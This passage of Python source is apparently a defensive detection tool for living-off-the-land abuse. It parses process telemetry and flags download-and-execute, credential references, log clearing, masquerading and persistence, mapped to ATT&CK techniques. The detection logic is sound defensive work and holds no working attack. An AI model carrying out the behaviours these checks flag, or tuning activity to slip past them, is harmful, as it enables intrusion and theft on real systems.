        return mask_url(urls[0]) if urls else ""

    def to_dict(self) -> dict:
        return {
            "timestamp": self.timestamp,
            "host": self.host,
            "account": self.account,
            "image": self.image,
            "parent_image": self.parent_image,
            "command_line": redact_command_line(self.command_line),
            "destination": self.destination_url,
            "event_id": self.event_id,
            "source": self.source,
        }


# Control characters that are never valid in telemetry text. A backslash
# (0x5C) is intentionally NOT included: it is common in Windows paths. Newline
# and carriage return are kept so multi-line records survive. C1 CSI (0x9B) is
# removed to prevent ANSI escape injection into terminals and reports.
_CTRL_CHARS = "".join(chr(c) for c in list(range(9)) + [11, 12] + list(range(14, 32)) + [127, 0x9B])
_CONTROL_RE = re.compile("[" + re.escape(_CTRL_CHARS) + "]")


def _clean(value: str) -> str:
    """Strip control characters that would corrupt reports or terminals."""
    return _CONTROL_RE.sub("", value or "")


def _event_from_row(row: dict) -> ProcessEvent:
    """Map a raw telemetry row onto a ProcessEvent (tolerant of source column names)."""
    # Normalise header case once: exports use Time/timestamp/TIMESTAMP alike.
    lowered = {str(k).strip().lower(): v for k, v in row.items()}

    def pick(*names: str) -> str:
        for name in names:
            value = lowered.get(name)
            if value is None:
                continue
            return value if isinstance(value, str) else json.dumps(value)
        return ""

    return ProcessEvent(
        timestamp=_clean(pick("timestamp", "time", "utc_time", "eventtime", "@timestamp")),
        host=_clean(
            pick("host", "hostname", "computer", "computer_name", "computername", "device_name")
        ),
        account=_clean(
            pick("account", "user", "username", "user_name", "subject_user_name", "operator")
        ),
        image=_clean(pick("image", "image_path", "executable", "file", "process_image")),
        parent_image=_clean(
            pick("parent_image", "parentimage", "parent_process", "parent_process_name")
        ),
        command_line=_clean(
            pick("command_line", "commandline", "cmdline", "command", "process_command_line")
        ),
        destination=_clean(pick("destination", "dest", "target", "remote_url", "url")),
        event_id=_clean(pick("event_id", "eventid")),
        source=_clean(pick("source", "sensor", "product")),
    )


def load_events(rows: Sequence[dict]) -> List[ProcessEvent]:
    """Build events from raw dict rows (already parsed JSON/CSV)."""
    return [_event_from_row(r) for r in rows if isinstance(r, dict)]


def _parse_rows(text: str) -> List[dict]:
    stripped = text.lstrip()
    if not stripped:
        return []
    if stripped.startswith("["):
        try:
            data = json.loads(text)
        except json.JSONDecodeError as exc:
            raise ValueError(f"invalid JSON telemetry: {exc}") from exc
        if not isinstance(data, list):
            raise ValueError("invalid JSON telemetry: expected an array of events")
        return [row for row in data if isinstance(row, dict)]
    if stripped.startswith("{"):
        try:
            data = json.loads(text)
        except json.JSONDecodeError:
            data = None
        if isinstance(data, dict):
            if isinstance(data.get("events"), list):
                return [row for row in data["events"] if isinstance(row, dict)]
            if "image" in data or "image_path" in data:
                return [data]
        rows: List[dict] = []
        for line in text.splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                item = json.loads(line)
            except json.JSONDecodeError:
                continue
            if isinstance(item, dict):
                rows.append(item)
        if not rows:
            raise ValueError("invalid JSON telemetry: no complete JSON object found")
        return rows
    rows = []
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            item = json.loads(line)
        except json.JSONDecodeError:
            continue
        if isinstance(item, dict):
            rows.append(item)
    if not rows:
        raise ValueError("invalid JSON telemetry: no complete JSON object found")
    return rows


def load_events_from_csv(path: str) -> List[ProcessEvent]:
    """Load process events from a CSV export (header row required).

    Malformed CSV (unclosed quotes, absurdly large fields) raises ValueError so
    the CLI can report a clean error instead of a traceback.
    """
    try:
        # Real exports can carry long command lines; allow up to 1 MiB per cell
        # instead of the 128 KiB default, while analysis stays capped separately.
        try:
            csv.field_size_limit(1024 * 1024)
        except OverflowError:  # pragma: no cover - only on exotic platforms
            pass
        with open(path, "r", encoding="utf-8-sig", newline="") as fh:
            reader = csv.DictReader(fh)
            rows = [dict(row) for row in reader]
    except csv.Error as exc:
        raise ValueError(f"invalid CSV in {path}: {exc}") from exc
    except UnicodeDecodeError as exc:
        raise ValueError(f"{path} is not valid UTF-8: {exc}") from exc
    return load_events(rows)


def _stream_jsonl(path: str) -> List[dict]:
    rows: List[dict] = []
    with open(path, "r", encoding="utf-8-sig") as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            try:
                item = json.loads(line)
            except json.JSONDecodeError:
                continue
            if isinstance(item, dict):
                rows.append(item)
    return rows


# Windows Event Log / Sysmon XML exports are common but are also a classic
# parser-attack surface: reject DTD/entity declarations (entity-expansion
# attacks) and cap the file size before handing the document to ElementTree.
_XML_MAX_BYTES = 64 * 1024 * 1024
_XML_FORBIDDEN = (b"<!DOCTYPE", b"<!ENTITY")

# Event ID 1 (Sysmon) and 4688 (Security) use different field names for the
# same facts; normalise both onto the ProcessEvent aliases.
_XML_DATA_ALIASES = {
    "utctime": "utc_time",
    "newprocessname": "image",
    "parentprocessname": "parent_image",
    "processcommandline": "command_line",
    "subjectusername": "account",
}


def load_events_from_xml(path: str) -> List[ProcessEvent]:
    """Load process events from a Windows Event Log / Sysmon XML export.

    Reads ``<Event>`` records and their ``<Data Name="...">`` fields, plus
    ``<Computer>``, ``<EventID>`` and the Sysmon ``UtcTime`` field. Documents
    with a DTD or ENTITY declaration are rejected before parsing.
    """
    try:
        size = os.path.getsize(path)
    except OSError as exc:
        raise ValueError(f"cannot read {path}: {exc}") from exc
    if size > _XML_MAX_BYTES:
        raise ValueError(
            f"{path} is larger than the {_XML_MAX_BYTES // (1024 * 1024)} MiB XML limit"
        )
    # Scan the whole document, not just a fixed prefix: a DTD hidden behind a
    # long comment would otherwise slip past the check (the size cap above
    # bounds the read).
    with open(path, "rb") as fh:
        content = fh.read().upper()
    if any(token in content for token in _XML_FORBIDDEN):
        raise ValueError("XML with a DTD/ENTITY declaration is not accepted")

    try:
        tree = ElementTree.parse(path)  # nosec B405,B314
    except ElementTree.ParseError as exc:
        raise ValueError(f"invalid XML in {path}: {exc}") from exc

    rows: List[dict] = []
    for element in tree.iter():
        if element.tag.rsplit("}", 1)[-1].lower() != "event":
            continue
        row: Dict[str, str] = {}
        for child in element.iter():
            tag = child.tag.rsplit("}", 1)[-1].lower()
            text = (child.text or "").strip()
            if not text:
                continue
            if tag == "data":
                # Attributes are case-sensitive in XML (Sysmon uses "Name");
                # match them insensitively so both spellings work.
                name = next(
                    (value for key, value in child.attrib.items() if key.lower() == "name"),
                    "",
                )
                if name:
                    key = name.strip().lower()
                    row[_XML_DATA_ALIASES.get(key, key)] = text
            elif tag in ("computer", "eventid"):
                row[tag] = text
        if row:
            rows.append(row)
    return load_events(rows)


def load_events_from_path(path: str) -> List[ProcessEvent]:
    """Load process events from a file.

    Supported formats: JSON array, JSON object with an ``events`` list,
    JSON-lines (streamed for large exports), CSV with a header row, and
    Windows Event Log / Sysmon XML.
    """
    lower = path.lower()
    if lower.endswith(".csv"):
        return load_events_from_csv(path)
    if lower.endswith(".xml"):
        return load_events_from_xml(path)
    if lower.endswith((".jsonl", ".ndjson")):
        rows = _stream_jsonl(path)
        if rows:
            return load_events(rows)
        # Fallback: a .jsonl file that is actually a JSON array/object.
        with open(path, "r", encoding="utf-8-sig") as fh:
            return load_events(_parse_rows(fh.read()))
    with open(path, "r", encoding="utf-8-sig") as fh:
        text = fh.read()
    return load_events(_parse_rows(text))


# ---------------------------------------------------------------------------
# Per-event evaluation
# ---------------------------------------------------------------------------


@dataclass
class Signal:
    key: str
    label: str
    severity: str  # info | low | medium | high
    detail: str
    hypothesis: str = ""
    technique: str = ""

    def to_dict(self) -> dict:
        return {
            "key": self.key,
            "label": self.label,
            "severity": self.severity,
            "detail": self.detail,
            "hypothesis": self.hypothesis,
            "technique": self.technique,
        }


@dataclass
class Finding:
    event: ProcessEvent
    binary: str
    binary_role: str
    parent_executable: str
    signals: List[Signal] = field(default_factory=list)

    @property
    def severity_rank(self) -> int:
        return max((_SEVERITY_RANK.get(s.severity, 0) for s in self.signals), default=0)

    @property
    def severity(self) -> str:
        return _SEVERITY_NAMES.get(self.severity_rank, "info")

    @property
    def score(self) -> int:
        """Advisory 0-100 suspicion score; higher = investigate first."""
        weight = {"low": 15, "medium": 35, "high": 60}
        total = sum(weight.get(s.severity, 0) for s in self.signals)
        if len(self.signals) > 2:
            total = int(total * 0.85 + (len(self.signals) - 2) * 5)
        return max(0, min(100, total))

    @property
    def confidence(self) -> str:
        """How much independent signal agrees with itself (low|medium|high)."""
        highs = sum(1 for s in self.signals if s.severity == "high")
        meds = sum(1 for s in self.signals if s.severity == "medium")
        if highs >= 1 and (meds >= 1 or len(self.signals) >= 3):
            return "high"
        if highs or meds >= 2 or len(self.signals) >= 2:
            return "medium"
        return "low"

    @property
    def techniques(self) -> List[str]:
        seen = []
        for s in self.signals:
            if s.technique and s.technique not in seen:
                seen.append(s.technique)
        return seen

    @property
    def hypothesis(self) -> str:
        if not self.signals:
            return "Context observed; no anomaly detected against the current baseline."
        hypotheses = [s.hypothesis for s in self.signals if s.hypothesis]
        return " ".join(hypotheses) if hypotheses else "Context observed; review for investigation."

    @property
    def decoded_preview(self) -> str:
        """Offline preview of encoded content, only when encoding was flagged."""
        if not any(sg.key == "encoding" for sg in self.signals):
            return ""
        return decode_preview(self.event.cmdline)

    def to_dict(self) -> dict:
        return {
            "timestamp": self.event.timestamp,
            "host": self.event.host,
            "account": self.event.account,
            "binary": self.binary,
            "binary_role": self.binary_role,
            "parent": self.parent_executable,
            "command_line": redact_command_line(self.event.command_line),
            "destination": self.event.destination_url,
            "score": self.score,
            "severity": self.severity,
            "confidence": self.confidence,
            "techniques": self.techniques,
            "hypothesis": self.hypothesis,
            "decoded_preview": self.decoded_preview,
            "signals": [s.to_dict() for s in self.signals],
        }


_SEVERITY_RANK = {"info": 0, "low": 1, "medium": 2, "high": 3}
_SEVERITY_NAMES = {v: k for k, v in _SEVERITY_RANK.items()}


def _first_technique(info: dict) -> str:
    techs = info.get("techniques") or []
    return techs[0] if techs else ""


def _masquerade_path(exe: str, image: str) -> str:
    """Return a detail string when a system binary lives outside a system dir."""
    if exe not in _SYSTEM_LIKE:
        return ""
    p = image.replace("/", "\\").strip().lower()
    if "\\" not in p:  # bare basename, cannot judge
        return ""
    if any(p.startswith(d) for d in _SYSTEM_DIRS):
        return ""
    return f"image={image}"


def _signals_for(event: ProcessEvent, baseline: Optional[Baseline]) -> List[Signal]:
    signals: List[Signal] = []
    exe = _catalog_key(event.executable)
    parent = event.parent_executable
    args = event.cmdline[:MAX_ANALYSIS_CHARS]
    info = LOTL_BINARIES.get(exe, {})
    first_tech = _first_technique(info)

    # 1. Unexpected parent (application/browser spawning a LotL binary).
    if parent in UNEXPECTED_PARENTS and exe in CHILD_OF_APP:
        signals.append(
            Signal(
                "parent_anomaly",
                "Unexpected parent process",
                "high",
                f"parent={parent}",
                f"Investigate why {parent} ({UNEXPECTED_PARENTS[parent]}) started {exe}. "
                "This matches the known office.exe -> powershell.exe pattern; confirm "
                "whether it is approved automation before escalating.",
                technique=first_tech,
            )
        )

    # 2. Outbound URL / transfer in arguments.
    raw_urls = URL_RE.findall(args)
    urls = [mask_url(u) for u in raw_urls]
    if urls:
        signals.append(
            Signal(
                "network_destination",
                "Arguments contain an outbound URL",
                "medium",
                f"url={urls[0]}",
                "Verify the destination is an authorised update, patch or automation "
                "endpoint. Unexpected destinations are a second-stage download hypothesis.",
                technique="T1105",
            )
        )
    elif DOWNLOAD_FLAG_RE.search(args):
        signals.append(
            Signal(
                "download_flag",
                "Arguments contain a download/transfer option",
                "low",
                "transfer-like option present",
                "Confirm the command fetches a file and which path it writes to.",
                technique="T1105",
            )
        )

    # 3. Execution/arguments from a staging directory.
    if any(hint in args.lower() for hint in STAGING_HINTS):
        signals.append(
            Signal(
                "staging_path",
                "Arguments reference a user-writable/staging path",
                "medium",
                "path contains TEMP, AppData, Downloads or /tmp",
                "Confirm this is the intended working directory. Execution from "
                "user-writable paths is a common LotL staging pattern.",
                technique="T1105",
            )
        )

    # 4. Encoding / obfuscation indicators.
    for pattern, label in ENCODING_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "encoding",
                    "Encoded/obfuscated content indicator",
                    "medium",
                    label,
                    "Encoded commands appear in both legitimate admin tooling and attacks. "
                    "Retrieve decoded content only via authorised forensic channels; "
                    "never execute it.",
                    technique="T1027",
                )
            )
            break

    # 5. Credential / token / exfiltration intent hints.
    for pattern, label in CREDENTIAL_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "credential_hint",
                    "Credential or token material referenced",
                    "medium",
                    label,
                    "An intent signal from argument text, not proof of misuse. Check whether "
                    "the account is authorised for this action. The tool does not read, log "
                    "or display secrets.",
                    technique="T1003",
                )
            )
            break

    # 6. Masquerading: system binary running from a non-system location.
    masq = _masquerade_path(exe, event.image)
    if masq:
        signals.append(
            Signal(
                "masquerade",
                "System binary running from an unexpected location",
                "high",
                masq,
                "A trusted-looking process name outside its normal system directory is a "
                "classic masquerading pattern. Verify the file hash and signer before "
                "trusting it.",
                technique="T1036.005",
            )
        )

    # 7. Proxy execution through a trusted binary.
    if exe in _PROXY_BINS and _PROXY_MARKERS.search(args):
        signals.append(
            Signal(
                "proxy_execution",
                "Trusted binary used for proxy execution",
                "high",
                f"binary={exe}",
                "This binary is commonly abused to load remote or scripted content while "
                "appearing legitimate. Inspect the referenced script/URL and whether the "
                "parent is trusted automation.",
                technique="T1218",
            )
        )

    # 8. Defense evasion / anti-forensics.
    for pattern, label in DEFENSE_EVASION_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "defense_evasion",
                    "Defense-evasion or anti-forensics command",
                    "high",
                    label,
                    "Commands that clear logs, delete shadow copies or weaken security "
                    "controls are rarely routine. Verify change control and who ran this.",
                    technique="T1562.001",
                )
            )
            break

    # 9. Persistence primitives.
    for pattern, label in PERSISTENCE_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "persistence",
                    "Possible persistence primitive",
                    "medium",
                    label,
                    "Scheduling or service/registry changes can be legitimate administration "
                    "or persistence. Confirm the change is expected and approved.",
                    technique="T1053.005",
                )
            )
            break

    # 10. Archive staging (collection before exfiltration).
    for pattern, label in ARCHIVE_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "archive_staging",
                    "Archive creation / staging",
                    "low",
                    label,
                    "Compressed or password-protected archives before a transfer can indicate "
                    "data staging. Correlate with destination and volume.",
                    technique="T1560.001",
                )
            )
            break

    # 11. Inline interpreter code (hard to audit).
    for pattern, label in INLINE_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "interpreter_inline",
                    "Interpreter running inline code",
                    "medium",
                    label,
                    "Inline code in arguments is common for both automation and droppers. "
                    "Capture the full command for review; do not execute it.",
                    technique="T1059",
                )
            )
            break

    # 12. Download-then-execute in one command.
    for pattern, label in DOWNLOAD_EXECUTE_PATTERNS:
        if pattern.search(args):
            signals.append(
                Signal(
                    "download_execute",
                    "Download-and-execute pattern",
                    "high",
                    label,
                    "Fetching and immediately executing remote content is high-risk. Treat the "
                    "destination and decoded payload as untrusted; analyse offline only.",
                    technique="T1105",
                )
            )
            break

    # 13. Destination reputation hints (weak, never a block).
    if raw_urls:
        flags = _destination_flags(raw_urls[0])
        if flags:
            signals.append(
                Signal(
                    "suspicious_destination",
                    "Destination has weak reputation indicators",
                    "medium",
                    ", ".join(flags),
                    "These are reputation hints, not proof. Confirm whether the host is an "
                    "approved service for this account.",
                    technique="T1567.002" if any("file-sharing" in f for f in flags) else "T1105",
                )
            )

    # 14. Baseline context for this host/account/binary(/parent).
    if baseline is not None:
        key = (event.host, event.account, exe)
        seen = baseline.occurrences.get(key, 0)
        if seen == 0:
            signals.append(
                Signal(
                    "baseline_novel",
                    "First observed for this host/account/binary",
                    "low",
                    "no prior occurrence in baseline window",
                    "Novelty alone is not suspicious (new software or admin tooling). "
                    "Correlate with the parent and destination signals.",
                )
            )
        elif seen == 1:
            signals.append(
                Signal(
                    "baseline_rare",
                    "Very rare for this host/account/binary",
                    "low",
                    "1 prior occurrence in baseline window",
                    "Rare use may be legitimate one-off automation. Compare with the "
                    "organisation baseline before treating it as anomalous.",
                )
            )
        elif parent:
            pkey = (event.host, event.account, exe, parent)
            if pkey not in baseline.parents:
                signals.append(
                    Signal(
                        "parent_novel",
                        "Known binary started by an unseen parent",
                        "low",
                        f"parent={parent}",
                        "The binary is familiar for this account but this parent is new. "
                        "Confirm whether the parent is expected to launch it.",
                    )
                )

    if not signals:
        signals.append(
            Signal("context_ok", "No anomaly detected", "info", "context consistent with baseline")
        )

    return signals


def _catalog_key(executable: str) -> str:
    """Catalog keys omit the extension (powershell, certutil, ...); accept .exe too."""
    return executable[:-4] if executable.lower().endswith(".exe") else executable


def evaluate(event: ProcessEvent, baseline: Optional[Baseline] = None) -> Finding:
    """Evaluate one event, returning a finding (never executing anything)."""
    exe = _catalog_key(event.executable)
    info = LOTL_BINARIES.get(exe, {})
    finding = Finding(
        event=event,
        binary=exe or "<unknown>",
        binary_role=info.get("role", "unmapped utility"),
        parent_executable=event.parent_executable,
    )
    if not info:
        # Documented out-of-scope: known-good/non-mapped binaries are not findings.
        finding.signals = [
            Signal("out_of_scope", "Not a mapped LotL binary", "info", f"binary={exe or 'unknown'}")
        ]
        return finding
    finding.signals = _signals_for(event, baseline)
    return finding


# ---------------------------------------------------------------------------
# Baseline
# ---------------------------------------------------------------------------


@dataclass
class Baseline:
    """Expectations learned per (host, account, binary[, parent]) from history."""

    window_days: int = 30
    occurrences: Dict[Tuple[str, str, str], int] = field(default_factory=dict)
    parents: Dict[Tuple[str, str, str, str], int] = field(default_factory=dict)
    generated_at: str = field(default_factory=lambda: _now_iso())

    def learn(self, events: Iterable[ProcessEvent], window_days: Optional[int] = None) -> Baseline:
        """Fold events into the baseline, restricted to the lookback window."""
        if window_days is not None:
            self.window_days = window_days
        cutoff = datetime.now(timezone.utc).timestamp() - self.window_days * 86400
        for ev in events:
            ts = _parse_ts(ev.timestamp)
            if ts is not None and ts < cutoff:
                continue
            binary = _catalog_key(ev.executable)
            key = (ev.host, ev.account, binary)
            self.occurrences[key] = self.occurrences.get(key, 0) + 1
            parent = ev.parent_executable
            if parent:
                pkey = (ev.host, ev.account, binary, parent)
                self.parents[pkey] = self.parents.get(pkey, 0) + 1
        return self

    def merge(self, other: Baseline) -> Baseline:
        """Fold another baseline into this one (several sites or sensors).

        Counts are summed, never averaged, so a host seen once in each of three
        exports counts as three observations.
        """
        for key, count in other.occurrences.items():
            self.occurrences[key] = self.occurrences.get(key, 0) + int(count)
        for key, count in other.parents.items():
            self.parents[key] = self.parents.get(key, 0) + int(count)
        return self

    def is_learned(self) -> bool:
        return bool(self.occurrences)

    def to_dict(self) -> dict:
        return {
            "schema_version": SCHEMA_VERSION,
            "window_days": self.window_days,
            "generated_at": self.generated_at,
            "occurrences": {
                f"{host}|{account}|{binary}": n
                for (host, account, binary), n in sorted(self.occurrences.items())
            },
            "parents": {
                f"{host}|{account}|{binary}|{parent}": n
                for (host, account, binary, parent), n in sorted(self.parents.items())
            },
        }

    @classmethod
    def from_dict(cls, data: dict) -> Baseline:
        baseline = cls(
            window_days=int(data.get("window_days", 30)), generated_at=data.get("generated_at", "")
        )
        for key, n in (data.get("occurrences") or {}).items():
            host, account, binary = _split_key(str(key))
            baseline.occurrences[(host, account, binary)] = int(n)
        for key, n in (data.get("parents") or {}).items():
            parts = str(key).split("|")
            if len(parts) == 4:
                baseline.parents[(parts[0], parts[1], parts[2], parts[3])] = int(n)
        return baseline


def baseline_drift(previous: Baseline, current: Baseline, limit: int = 200) -> dict:
    """Compare two baselines: what appeared, what vanished, what changed parent.

    Useful for reviewing a baseline refresh before trusting it: new binaries on a
    host are exactly the pairs whose rarity signal would disappear.
    """
    old_occ = set(previous.occurrences)
    new_occ = set(current.occurrences)
    old_parents = set(previous.parents)
    new_parents = set(current.parents)

    appeared = sorted(new_occ - old_occ)
    disappeared = sorted(old_occ - new_occ)
    added_parents = sorted(new_parents - old_parents)

    return {
        "counts": {
            "appeared": len(appeared),
            "disappeared": len(disappeared),
            "new_parents": len(added_parents),
        },
        "appeared": [
            {
                "host": host,
                "account": account,
                "binary": binary,
                "count": current.occurrences[(host, account, binary)],
            }
            for host, account, binary in appeared[:limit]
        ],
        "disappeared": [
            {
                "host": host,
                "account": account,
                "binary": binary,
                "count": previous.occurrences[(host, account, binary)],
            }
            for host, account, binary in disappeared[:limit]
        ],
        "new_parents": [
            {
                "host": host,
                "account": account,
                "binary": binary,
                "parent": parent,
                "count": current.parents[(host, account, binary, parent)],
            }
            for host, account, binary, parent in added_parents[:limit]
        ],
    }


def _split_key(key: str) -> Tuple[str, str, str]:
    parts = key.split("|", 2)
    while len(parts) < 3:
        parts.append("")
    return parts[0], parts[1], parts[2]


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def _parse_ts(value: Optional[str]) -> Optional[float]:
    if not value:
        return None
    try:
        dt = datetime.fromisoformat(str(value).replace("Z", "+00:00"))
    except ValueError:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.timestamp()


# ---------------------------------------------------------------------------
# Allowlist / suppression
# ---------------------------------------------------------------------------


def load_allowlist(path: str) -> List[dict]:
    """Load a suppression allowlist.

    The file may be a JSON list of rule objects or an object with an ``allow``
    list. Each rule may match on any of: host, account, binary, parent, signal.
    A rule with no matcher keys is ignored (never suppresses everything).
    """
    with open(path, "r", encoding="utf-8-sig") as fh:
        data = json.load(fh)
    if isinstance(data, dict):
        data = data.get("allow") or []
    if not isinstance(data, list):
        raise ValueError("allowlist must be a JSON list or an object with 'allow'")  # noqa: TRY004
    rules = [r for r in data if isinstance(r, dict)]
    # Reject rules that would suppress everything.
    return [
        r for r in rules if any(k in r for k in ("host", "account", "binary", "parent", "signal"))
    ]


def _is_suppressed(finding: Finding, allowlist: Sequence[dict]) -> bool:
    keys = {s.key for s in finding.signals}
    for rule in allowlist:
        if "host" in rule and rule["host"] != finding.event.host:
            continue
        if "account" in rule and rule["account"] != finding.event.account:
            continue
        if "binary" in rule and rule["binary"] != finding.binary:
            continue
        if "parent" in rule and rule["parent"] != finding.parent_executable:
            continue
        if "signal" in rule and rule["signal"] not in keys:
            continue
        if not any(k in rule for k in ("host", "account", "binary", "parent", "signal")):
            continue
        return True
    return False


# ---------------------------------------------------------------------------
# Aggregation
# ---------------------------------------------------------------------------


def _group(findings: Sequence[Finding], keyfn) -> List[dict]:
    grouped: Dict[str, List[Finding]] = defaultdict(list)
    for f in findings:
        grouped[keyfn(f)].append(f)
    rows = []
    for key, group in grouped.items():
        scores = [f.score for f in group]
        worst = max(group, key=lambda f: f.severity_rank, default=None)
        rows.append(
            {
                "key": key,
                "events": len(group),
                "high": sum(1 for f in group if f.severity_rank == 3),
                "medium": sum(1 for f in group if f.severity_rank == 2),
                "low": sum(1 for f in group if f.severity_rank == 1),
                "max_score": max(scores) if scores else 0,
                "avg_score": round(sum(scores) / len(scores), 1) if scores else 0,
                "top_signal": worst.signals[0].key if worst and worst.signals else "",
            }
        )
    rows.sort(key=lambda r: (-r["max_score"], -r["events"]))
    return rows


def _technique_rows(findings: Sequence[Finding]) -> List[dict]:
    counts: Dict[str, int] = defaultdict(int)
    for f in findings:
        for s in f.signals:
            if s.technique:
                counts[s.technique] += 1
    rows = [
        {"id": tid, "name": ATTACK_TECHNIQUES.get(tid, ""), "count": n} for tid, n in counts.items()
    ]
    rows.sort(key=lambda r: (-r["count"], r["id"]))
    return rows


def aggregate(findings: Sequence[Finding]) -> dict:
    """Aggregate findings by host, account and binary."""
    return {
        "by_host": _group(findings, lambda f: f.event.host or "<unknown>"),
        "by_account": _group(findings, lambda f: f.event.account or "<unknown>"),
        "by_binary": _group(findings, lambda f: f.binary),
        "by_technique": _technique_rows(findings),
    }


def _is_downloader(event: ProcessEvent) -> bool:
    return bool(URL_RE.search(event.cmdline)) or bool(DOWNLOAD_FLAG_RE.search(event.cmdline))


def _is_shell(event: ProcessEvent) -> bool:
    info = LOTL_BINARIES.get(_catalog_key(event.executable), {})
    return bool(info.get("shell"))


def filter_events(
    events: Sequence[ProcessEvent],
    since: Optional[str] = None,
    until: Optional[str] = None,
    hosts: Optional[Sequence[str]] = None,
    accounts: Optional[Sequence[str]] = None,
    binaries: Optional[Sequence[str]] = None,
) -> List[ProcessEvent]:
    """Scope an analysis to a time window, hosts, accounts or binaries.

    Filters are applied *after* the baseline is learned, so rarity keeps its
    meaning for the whole estate. Events without a parseable timestamp are
    dropped when a time window is requested (they cannot be placed in it).
    """
    since_ts = _parse_ts(since) if since else None
    until_ts = _parse_ts(until) if until else None
    if since and since_ts is None:
        raise ValueError(f"cannot parse --since timestamp: {since}")
    if until and until_ts is None:
        raise ValueError(f"cannot parse --until timestamp: {until}")
    if since_ts is not None and until_ts is not None and since_ts > until_ts:
        raise ValueError("--since is later than --until")

    hostset = {h.strip().lower() for h in hosts or [] if h.strip()}
    acctset = {a.strip().lower() for a in accounts or [] if a.strip()}
    binset = {_catalog_key(b.strip().lower()) for b in binaries or [] if b.strip()}

    kept: List[ProcessEvent] = []
    for event in events:
        if hostset and event.host.strip().lower() not in hostset:
            continue
        if acctset and event.account.strip().lower() not in acctset:
            continue
        if binset and _catalog_key(event.executable) not in binset:
            continue
        if since_ts is not None or until_ts is not None:
            ts = _parse_ts(event.timestamp)
            if ts is None:
                continue
            if since_ts is not None and ts < since_ts:
                continue
            if until_ts is not None and ts > until_ts:
                continue
        kept.append(event)
    return kept


def field_coverage(events: Sequence[ProcessEvent]) -> dict:
    """Percentage of events carrying each field, to expose telemetry gaps."""
    total = len(events)
    if not total:
        return {}
    fields = (
        "timestamp",
        "host",
        "account",
        "image",
        "parent_image",
        "command_line",
        "destination",
    )
    coverage = {
        name: round(100.0 * sum(1 for e in events if getattr(e, name)) / total, 1)
        for name in fields
    }
    return coverage


def detect_chains(events: Sequence[ProcessEvent], minutes: int = 15) -> List[dict]:
    """Heuristically link a download event to a subsequent shell execution.

    Purely advisory: it groups events by host/account and flags a download
    followed by a shell start within ``minutes``. Unparseable timestamps are
    skipped rather than guessed.
    """
    by_actor: Dict[Tuple[str, str], List[ProcessEvent]] = defaultdict(list)
    for ev in events:
        by_actor[(ev.host, ev.account)].append(ev)

    chains: List[dict] = []
    for (host, account), evs in by_actor.items():
        timed = [(_parse_ts(e.timestamp), e) for e in evs]
        timed = [(t, e) for t, e in timed if t is not None]
        timed.sort(key=lambda x: x[0])
        last_download: Optional[Tuple[float, ProcessEvent]] = None
        for ts, ev in timed:
            if _is_downloader(ev):
                last_download = (ts, ev)
            elif _is_shell(ev) and last_download is not None:
                delta = ts - last_download[0]
                if 0 <= delta <= minutes * 60:
                    chains.append(
                        {
                            "host": host,
                            "account": account,
                            "download_at": last_download[1].timestamp,
                            "execute_at": ev.timestamp,
                            "download_binary": _catalog_key(last_download[1].executable),
                            "execute_binary": _catalog_key(ev.executable),
                            "gap_seconds": int(delta),
                        }
                    )
                    last_download = None
    chains.sort(key=lambda c: c.get("execute_at", ""))
    return chains[:100]


def build_report(
    events: Sequence[ProcessEvent],
    baseline: Optional[Baseline] = None,
    include_unmapped: bool = False,
    allowlist: Optional[Sequence[dict]] = None,
    dedupe: bool = False,
    filters: Optional[dict] = None,
    baseline_drift: Optional[dict] = None,
) -> dict:
    """Evaluate events and return an aggregated, serialisable report."""
    if baseline is None:
        baseline = Baseline()
    findings: List[Finding] = []
    suppressed = 0
    for ev in events:
        finding = evaluate(ev, baseline if baseline.is_learned() else None)
        if not include_unmapped and finding.signals and finding.signals[0].key == "out_of_scope":
            continue
        if allowlist and _is_suppressed(finding, allowlist):
            suppressed += 1
            continue
        findings.append(finding)

    findings.sort(key=lambda f: (-f.score, f.event.timestamp or "", f.event.host))

    # "Mapped" means the binary is in the LotL catalog - not merely that the
    # event produced a finding (out-of-scope events can be included on request).
    mapped_events = sum(1 for ev in events if _catalog_key(ev.executable) in LOTL_BINARIES)

    duplicates = 0
    if dedupe:
        unique: List[Finding] = []
        seen = set()
        for f in findings:
            sig = (
                f.event.host,
                f.event.account,
                f.binary,
                f.parent_executable,
                tuple(sorted(s.key for s in f.signals)),
            )
            if sig in seen:
                duplicates += 1
                continue
            seen.add(sig)
            unique.append(f)
        findings = unique

    return {
        "tool": "depdrift lotl",
        "tool_version": TOOL_VERSION,
        "schema_version": SCHEMA_VERSION,
        "generated_at": _now_iso(),
        "baseline_window_days": baseline.window_days,
        "baseline_learned": baseline.is_learned(),
        "baseline_generated_at": baseline.generated_at,
        "events_total": len(events),
        "events_mapped": mapped_events,
        "suppressed": suppressed,
        "duplicates": duplicates,
        "filters": filters or {},
        "baseline_drift": baseline_drift or {},
        "field_coverage": field_coverage(events),
        "summary": _summary(findings),
        "techniques": _technique_rows(findings),
        "chains": detect_chains(events),
        "by_host": _group(findings, lambda f: f.event.host or "<unknown>"),
        "by_account": _group(findings, lambda f: f.event.account or "<unknown>"),
        "by_binary": _group(findings, lambda f: f.binary),
        "by_technique": _technique_rows(findings),
        "findings": [f.to_dict() for f in findings],
    }


def _summary(findings: Sequence[Finding]) -> dict:
    return {
        "high": sum(1 for f in findings if f.severity_rank == 3),
        "medium": sum(1 for f in findings if f.severity_rank == 2),
        "low": sum(1 for f in findings if f.severity_rank == 1),
        "info": sum(1 for f in findings if f.severity_rank == 0),
        "total": len(findings),
        "mapped": len(findings),
    }


# ---------------------------------------------------------------------------
# Offline demo telemetry (deterministic, no network, for first run / tests)
# ---------------------------------------------------------------------------

DEMO_EVENTS: List[dict] = [
    # Routine patching: same parent, same script, many days -> benign baseline.
    {
        "timestamp": "2026-11-02T09:00:00Z",
        "host": "ws-042",
        "account": "CORP\\svc-patch",
        "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
